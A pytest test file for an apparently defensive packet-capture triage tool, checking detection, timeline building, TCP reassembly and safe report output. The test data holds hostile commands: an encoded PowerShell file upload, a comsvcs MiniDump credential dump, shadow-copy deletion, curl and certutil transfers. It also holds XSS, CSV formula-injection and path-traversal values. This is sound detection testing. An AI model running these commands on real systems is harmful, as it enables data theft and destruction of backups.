"""Offline tests using made-up captures: python -m pytest pcap_triage/tests"""
import base64
import csv
import gzip
import json
import re
import struct
import sys
from pathlib import Path

import pytest

HERE = Path(__file__).resolve().parent
sys.path[:0] = [str(HERE), str(HERE.parent)]
import make_capture as K  # noqa: E402
import pcap_triage as T  # noqa: E402


def analyze(b, tmp_path, **kw):
    f = tmp_path / "c.pcapng"
    b.save(f)
    T.Store.used = 0
    cap = T.Capture(f, **kw)
    cap.load()
    return T.Analysis(cap).run()


def conn(an, port):
    return next(r for r in an.recs if r["k"] == "connection" and r["f"].get("port") == port)


@pytest.fixture
def demo(tmp_path):
    return analyze(K.demo(), tmp_path)


def test_demo_answers(demo):
    a = {x["q"]: [y["t"] for y in x["a"]] for x in demo.answers()}
    prog = a["Which program is suspicious, and what did it connect to?"]
    assert "CouponPrinter.exe, PID 7316" in prog[0] and "192.168.50.66:7777" in prog[0]
    assert "cmd.exe" in prog[1] and "started by CouponPrinter.exe (PID 7316)" in prog[1] and not any("browser.exe, PID" in x for x in prog)
    assert a["What was downloaded, and from where?"][0].startswith("CouponPrinter.exe (Windows program")
    assert a["Were any logins visible?"] == ["Web form login: sam / NotReal1!"]


def test_scores_and_reasons(demo):
    c = conn(demo, 7777)
    assert c["l"] == T.HIGH and c["f"]["pid"] == 7316 and any("raw connection" in w for w in c["w"])
    assert any("command-line" in w for w in conn(demo, 7778)["w"])
    assert any("steady timer" in w for w in conn(demo, 9001)["w"])
    assert all(r["l"] == T.INFO for r in demo.recs if r["k"] == "connection" and r["f"].get("port") == 443)


def test_story_order_links_and_gaps(demo):
    st = demo.story()
    got = [(s["title"].split(" (PID")[0].split(" downloaded")[0], s["sure"]) for s in st["steps"]]
    assert got == [("browser.exe looked up free-coupons.example", "confirmed"), ("browser.exe", "confirmed"), ("CouponPrinter.exe", "inferred"), ("CouponPrinter.exe", "confirmed"),
                   ("cmd.exe", "confirmed"), ("A command-line session ran between cmd.exe", "confirmed"), ("explorer.exe", "inferred"), ("powershell.exe", "inferred"),
                   ("powershell.exe", "inferred"), ("CouponPrinter.exe", "confirmed")]
    assert [s["t"] for s in st["steps"]] == sorted(s["t"] for s in st["steps"])
    by = {s["title"]: s for s in st["steps"]}
    assert by["explorer.exe (PID 3300) connected to 192.168.50.66:7777"]["tech"].startswith("T1055")
    sent = next(s for t, s in by.items() if t.startswith("powershell.exe (PID 8204) sent"))
    assert sent["tech"].startswith("T1048.003")
    assert any("recipes.txt" in n for s in st["steps"] for n in s["notes"])
    assert any("PID 8811" in g for g in st["gaps"]) and any("explorer.exe" in g for g in st["gaps"])
    for s in st["steps"]:
        r = demo.recs[s["r"]]
        assert s["title"].split(" ")[0] in r["s"] + json.dumps(r["f"]) or "session" in s["title"]


def test_no_story_without_a_reason(tmp_path):
    b = K.Builder()
    b.process(5, "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -ep bypass -File C:\\it\\inventory.ps1", 1)
    b.dns("intranet.example", "192.168.50.9", 5)
    b.tcp("192.168.50.9", 443, [(0, K.hello("intranet.example")), (1, b"\x17\x03\x03aaa")], 5)
    b.tcp("192.168.50.9", 80, [(0, b"GET /gateway/gateway.dll HTTP/1.1\r\nHost: h\r\n\r\n"), (1, b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 5\r\n\r\nhello")], 5)
    assert not analyze(b, tmp_path).story()["steps"]


def test_shared_hosting_is_not_linked(tmp_path):
    b, exe = K.Builder(), K.fake_exe()
    b.tcp("9.9.9.9", 80, [(0, b"GET /a.exe HTTP/1.1\r\nHost: bad.example\r\n\r\n"), (1, b"HTTP/1.1 200 OK\r\nContent-Length: %d\r\n\r\n" % len(exe) + exe)])
    b.tcp("9.9.9.9", 443, [(0, K.hello("bakery.example")), (1, b"\x17\x03\x03aaa")])
    assert [s["title"].split(" ")[1] for s in analyze(b, tmp_path).story()["steps"]] == ["downloaded"]


@pytest.mark.parametrize("cmd,tech", [
    ("powershell -enc " + base64.b64encode("(New-Object Net.WebClient).UploadFile('http://x/','C:\\a b\\q.docx')".encode("utf-16-le")).decode(), "T1048"),
    ("rundll32 C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\t\\l.dmp full", "T1003"),
    ("vssadmin.exe delete shadows /all /quiet", "T1490"), ("curl.exe -T C:\\t\\a.zip http://x/", "T1048"), ("schtasks /create /tn a /tr b", "T1053.005"),
    ("certutil -urlcache -f http://x/a.exe a.exe", "T1105"), ("rar.exe a -hpSecret out.rar C:\\d", "T1560.001"),
    ("curl.exe -f https://example.com/health", None), ("chrome.exe --type=utility --enable-features=x", None), ("powershell -File backup.ps1 -Event daily", None)])
def test_command_line_checks(cmd, tech):
    p = dict(cmdline=cmd, path="")
    T.read_command(p)
    found = [t for _, _, t in p["cmd"]]
    assert tech in found if tech else not found
    if "-enc" in cmd:
        assert "UploadFile" in p["decoded"] and p["names"] == ["C:\\a b\\q.docx"]


def test_answers_open_the_right_record(demo):
    for card in demo.answers():
        for line in card["a"]:
            if line["r"] is not None:
                assert demo.recs[line["r"]]["i"] == line["r"]
    line = demo.answers()[1]["a"][0]
    assert demo.recs[line["r"]]["f"]["pid"] == 7316


def test_tcp_out_of_order_duplicate_and_overlap(tmp_path):
    b, a, z = K.Builder(), (K.VICTIM, 50001), ("9.9.9.9", 5555)
    b.seg(a, z, 2, seq=0xfffffffa)  # sequence numbers wrap part-way through
    s = 0xfffffffb
    for off, d in ((0, b"hello "), (12, b"again"), (6, b"world "), (6, b"world "), (3, b"lo wor")):
        b.seg(a, z, 0x18, d, seq=s + off)
    assert analyze(b, tmp_path).cap.conns[0].data(0) == b"hello world again"


def test_missing_packets_are_reported_not_hidden(tmp_path):
    b, a, z = K.Builder(), (K.VICTIM, 50001), ("9.9.9.9", 5555)
    b.seg(a, z, 2, seq=0)
    b.seg(a, z, 0x18, b"one", seq=1)
    b.seg(a, z, 0x18, b"three", seq=100)
    an = analyze(b, tmp_path)
    assert an.cap.conns[0].data(0) == b"onethree" and conn(an, 5555)["f"]["gaps"]


def test_same_ports_reused_is_two_connections(tmp_path):
    b = K.Builder()
    b.tcp("9.9.9.9", 5555, [(0, b"a")], isn=1)
    b.port -= 1
    b.tcp("9.9.9.9", 5555, [(0, b"b")], isn=99999)
    assert [c.data(0) for c in analyze(b, tmp_path).cap.conns] == [b"a", b"b"]


def test_http_chunked_gzip_and_name(tmp_path):
    z = gzip.compress(K.fake_exe())
    body = b"".join(b"%x\r\n%s\r\n" % (len(z[i:i + 7]), z[i:i + 7]) for i in range(0, len(z), 7)) + b"0\r\n\r\n"
    b = K.Builder()
    b.tcp("9.9.9.9", 80, [(0, b"GET /x HTTP/1.1\r\nHost: h\r\n\r\n"), (1, b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\nContent-Encoding: gzip\r\n"
          b'Content-Disposition: attachment; filename="../../a%20b.exe"\r\n\r\n' + body)])
    f = analyze(b, tmp_path).files[0]
    assert f["name"] == "a b.exe" and f["type"] == "Windows program" and f["body"] == K.fake_exe() and f["whole"]


def test_reused_pid_uses_the_record_before_the_packet(tmp_path):
    b = K.Builder()
    b.process(5, "first.exe")
    b.tcp("9.9.9.9", 1111, [(0, b"a")], 5)
    b.process(5, "second.exe")
    b.tcp("9.9.9.9", 2222, [(0, b"a")], 5)
    an = analyze(b, tmp_path)
    assert (conn(an, 1111)["f"]["process"], conn(an, 2222)["f"]["process"]) == ("first.exe", "second.exe")


def test_frame_numbers_follow_the_wireshark_version(tmp_path):
    b = K.Builder()
    b.process(5, "a.exe")
    b.tcp("9.9.9.9", 1111, [(0, b"a")], 5)
    assert conn(analyze(b, tmp_path), 1111)["f"]["frame"] == 1
    assert conn(analyze(b, tmp_path, old_numbers=True), 1111)["f"]["frame"] == 2


def test_port_scan(tmp_path):
    b = K.Builder()
    for p in range(1, 60):
        b.tcp("192.168.50.9", p, [], answer=False)
    an = analyze(b, tmp_path)
    assert any("59 ports on 192.168.50.9" in x["t"] for c in an.answers() for x in c["a"])


def test_no_process_records_is_said_plainly(tmp_path):
    b = K.Builder()
    b.tcp("9.9.9.9", 80, [(0, b"x")])
    assert "no process records" in analyze(b, tmp_path).answers()[0]["none"]


def test_damaged_files_keep_what_was_readable(tmp_path):
    f = tmp_path / "x.pcapng"
    K.demo().save(f)
    raw = f.read_bytes()
    for cut in (len(raw) - 5, len(raw) // 2, 200):
        f.write_bytes(raw[:cut])
        c = T.Capture(f)
        c.load()
        T.Analysis(c).run().answers()
        assert c.reader.warnings
    f.write_bytes(b"not a capture, just some text here")
    with pytest.raises(SystemExit):
        T.Capture(f).load()


def test_output_is_safe_and_complete(tmp_path):
    bad = "</script><script>alert(1)</script>"
    b = K.Builder()
    b.process(5, bad, cmd="=cmd|' /C calc'!A0")
    exe = K.fake_exe()
    b.tcp("9.9.9.9", 8081, [(0, b"GET /..%5C..%5Cevil.exe HTTP/1.1\r\nHost: " + bad.encode() + b"\r\n\r\n"), (1, b"HTTP/1.1 200 OK\r\nContent-Length: %d\r\n\r\n" % len(exe) + exe)], 5)
    f, out = tmp_path / "c.pcapng", tmp_path / "out"
    b.save(f)
    assert T.main([str(f), "-o", str(out), "--extract"]) == 0
    page = (out / "dashboard.html").read_text(encoding="utf-8")
    data = json.loads(gzip.decompress(base64.b64decode(re.search(r'id="data">([^<]*)<', page).group(1))))
    assert bad not in page and any(bad in r["s"] for r in data["recs"])
    assert "unsafe-inline" not in re.search(r"script-src[^;]*", page).group(0)
    assert next(csv.DictReader(open(out / "processes.csv", encoding="utf-8-sig")))["cmdline"].startswith("'=")
    assert [p.suffix for p in (out / "files").iterdir()] == [".bin"] and struct.unpack("<H", next((out / "files").iterdir()).read_bytes()[:2])
